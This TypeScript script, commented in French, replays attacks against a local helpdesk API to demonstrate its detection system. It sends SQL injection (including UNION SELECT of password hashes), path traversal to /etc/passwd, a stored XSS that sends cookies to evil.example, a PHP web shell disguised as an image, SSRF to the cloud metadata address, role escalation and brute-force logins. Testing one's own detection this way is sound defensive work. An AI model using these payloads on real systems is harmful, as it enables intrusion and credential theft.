// Rejoue une série d'attaques contre NOTRE instance locale, pour la démo de détection (§4.7 du cahier des charges).
// À n'utiliser que sur votre propre environnement.
// Usage : API_URL=http://localhost:3000 ATTACK_EMAIL=fatma.amri@exemple.tn ATTACK_PASSWORD='...' npm run replay:attacks
//
// L'attaque honeytoken est jouée en dernier : elle bannit l'IP source pendant 1 h (redémarrer l'API pour lever le bannissement).

const API = process.env.API_URL ?? 'http://localhost:3000'
const EMAIL = process.env.ATTACK_EMAIL ?? 'fatma.amri@exemple.tn'
const PASSWORD = process.env.ATTACK_PASSWORD
if (!PASSWORD) {
  console.error('ATTACK_PASSWORD manquant (mot de passe du compte client de démo).')
  process.exit(1)
}

const H = { 'X-Requested-With': 'sentinel' }
let cookie = ''

async function call(method: string, path: string, body?: unknown, form?: FormData) {
  const res = await fetch(API + path, {
    method,
    headers: { ...H, ...(body ? { 'Content-Type': 'application/json' } : {}), ...(cookie ? { Cookie: cookie } : {}) },
    body: form ?? (body ? JSON.stringify(body) : undefined),
  })
  const set = res.headers.get('set-cookie')
  if (set) cookie = set.split(';')[0]
  return res.status
}

const results: Array<{ attaque: string; requête: string; code: number }> = []
async function attack(name: string, label: string, run: () => Promise<number>) {
  const code = await run()
  results.push({ attaque: name, requête: label, code })
}

await attack('Connexion (client)', `POST /api/auth/login ${EMAIL}`, () => call('POST', '/api/auth/login', { email: EMAIL, password: PASSWORD }))
await attack('n°1 Injection SQL', "GET /api/tickets?q=' OR 1=1--", () => call('GET', `/api/tickets?q=${encodeURIComponent("' OR 1=1--")}`))
await attack('n°1 Injection SQL (UNION)', 'GET /api/tickets?q=x UNION SELECT …', () => call('GET', `/api/tickets?q=${encodeURIComponent("x' UNION SELECT email, password_hash FROM users--")}`))
await attack('n°3 IDOR', 'GET /api/tickets/1050 (ticket d’un autre client)', () => call('GET', '/api/tickets/1050'))
await attack('n°4 Élévation de rôle', 'PATCH /api/users/me {"role":"admin"}', () => call('PATCH', '/api/users/me', { role: 'admin' }))
await attack('Accès admin', 'GET /api/admin/users', () => call('GET', '/api/admin/users'))
await attack('n°8 Path traversal', 'GET /api/tickets/attachments/..%2f..%2fetc%2fpasswd', () => call('GET', '/api/tickets/attachments/..%2f..%2fetc%2fpasswd'))

const xss = new FormData()
xss.set('body', '<script>fetch("https://evil.example/?c="+document.cookie)</script>')
await attack('n°2 XSS stocké', 'POST /api/tickets/1051/messages <script>', () => call('POST', '/api/tickets/1051/messages', undefined, xss))

const base = { title: 'Ticket de test attaque', category: 'Technique', priority: 'basse', description: 'Rejeu automatique pour la démo.' }
const up = new FormData()
Object.entries(base).forEach(([k, v]) => up.set(k, v))
up.set('file', new Blob(['<?php system($_GET["c"]); ?>'], { type: 'image/png' }), 'shell.png')
await attack('n°7 Upload malveillant', 'POST /api/tickets fichier shell.png (PHP)', () => call('POST', '/api/tickets', undefined, up))

const ssrf = new FormData()
Object.entries(base).forEach(([k, v]) => ssrf.set(k, v))
ssrf.set('screenshotUrl', 'http://169.254.169.254/latest/meta-data/')
await attack('n°12 SSRF', 'POST /api/tickets screenshotUrl=169.254.169.254', () => call('POST', '/api/tickets', undefined, ssrf))

cookie = ''
for (let i = 1; i <= 5; i++) {
  await attack('n°9 Force brute', `POST /api/auth/login n.karoui (essai ${i})`, () => call('POST', '/api/auth/login', { email: 'n.karoui@exemple.tn', password: `essai-${i}` }))
}
await attack('Honeytoken', 'POST /api/auth/login admin.backup', () => call('POST', '/api/auth/login', { email: 'admin.backup@sentinel.local', password: 'Backup2024!' }))
await attack('Après bannissement', 'GET /api/health', () => call('GET', '/api/health'))

console.table(results)
console.log('\nOuvrez le Security Center (admin) ou Grafana : chaque ligne doit apparaître dans les détections.')
